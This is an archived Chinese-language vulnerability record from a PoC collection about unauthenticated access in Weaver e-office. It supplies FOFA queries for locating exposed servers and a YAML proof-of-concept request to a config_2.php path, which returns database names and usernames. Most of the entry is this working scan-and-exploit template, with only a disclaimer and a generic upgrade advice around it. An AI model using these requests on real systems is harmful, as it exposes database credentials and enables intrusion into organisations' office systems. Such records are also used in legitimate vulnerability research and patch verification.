---
title: 泛微e-office 未授权访问
cve: ''
severity: 中危
type: 认证绕过/未认证
vendor: 泛微
product: 泛微eoffice
published: '2023-10-18'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2023-5285.html
biupoc_url: https://poc.biu.life/ti/vfuv4gCtjkOslffFxlFwbzRhJ6nhuJTkiyyXCH7B1WL5m8rLOZEBpEGVD2HWwPK0VptteVKi7-6i
references:
- https://www.ddpoc.com/DVB-2023-5285.html
---

# 泛微e-office 未授权访问

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vfuv4gCtjkOslffFxlFwbzRhJ6nhuJTkiyyXCH7B1WL5m8rLOZEBpEGVD2HWwPK0VptteVKi7-6i) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：认证绕过/未认证
- **影响产品**：泛微eoffice
- **收录日期**：2023-10-18
- **PoC 状态**：Public

## 描述

泛微e-office是一种企业办公自动化软件解决方案，由中国的泛微网络科技股份有限公司开发和提供。它旨在帮助企业提高办公效率、优化业务流程和信息管理。泛微e-office存在未授权访问，攻击者可以访问页面获取敏感信息。

## PoC

```http
## 泛微e-office 未授权访问



## fofa

```

(body="login.php"&&body="eoffice")||body="/general/login/index.php"

icon_hash="1578525679"

```



## POC  yaml格式

```

detail:

  ID: 5285

  Author: 匿名作者

  Name: 泛微e-office 未授权访问

  Description: 泛微e-office是一种企业办公自动化软件解决方案，由中国的泛微网络科技股份有限公司开发和提供。它旨在帮助企业提高办公效率、优化业务流程和信息管理。泛微e-office

    存在未授权访问，攻击者可以访问页面获取敏感信息。

  Identifier:

    DVB: DVB-2023-5285

  VulnClass:

  - 认证绕过/未认证

  Category:

  - 应用服务

  Manufacturer: 泛微

  Product: e-office

  Type: 1

  Status: 1

  Scanable: 1

  Level: 2

  DisclosureDate: '2023-10-18'

  Is0day: false

  IncludeExp: false

  Weakable: false

  IsXc: false

  IsCommon: false

  IsCallBack: false

  Condition: (body="login.php"&&body="eoffice")||body="/general/login/index.php"

  Solutions:

  - 请关注厂商的修复版本，并及时更新到最新版本.

poc:

  relative: req0

  session: false

  requests:

  - method: GET

    timeout: 10

    path: /building/backmgr/urlpage/mobileurl/config_2.php

    headers:

      User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like

        Gecko) Chrome/83.0.2597.132 Safari/537.36

    follow_redirects: true

    matches: (code.eq("200") && body.contains("数据库名") && body.contains("用户名"))

```





## 漏洞复现

/building/backmgr/urlpage/mobileurl/config_2.php



![](./assets/20231020132337.png)
```

独立文件：[`pocs/2023/2023_泛微e-office-未授权访问.http`](../../pocs/2023/2023_泛微e-office-未授权访问.http)


## 参考链接

- https://www.ddpoc.com/DVB-2023-5285.html
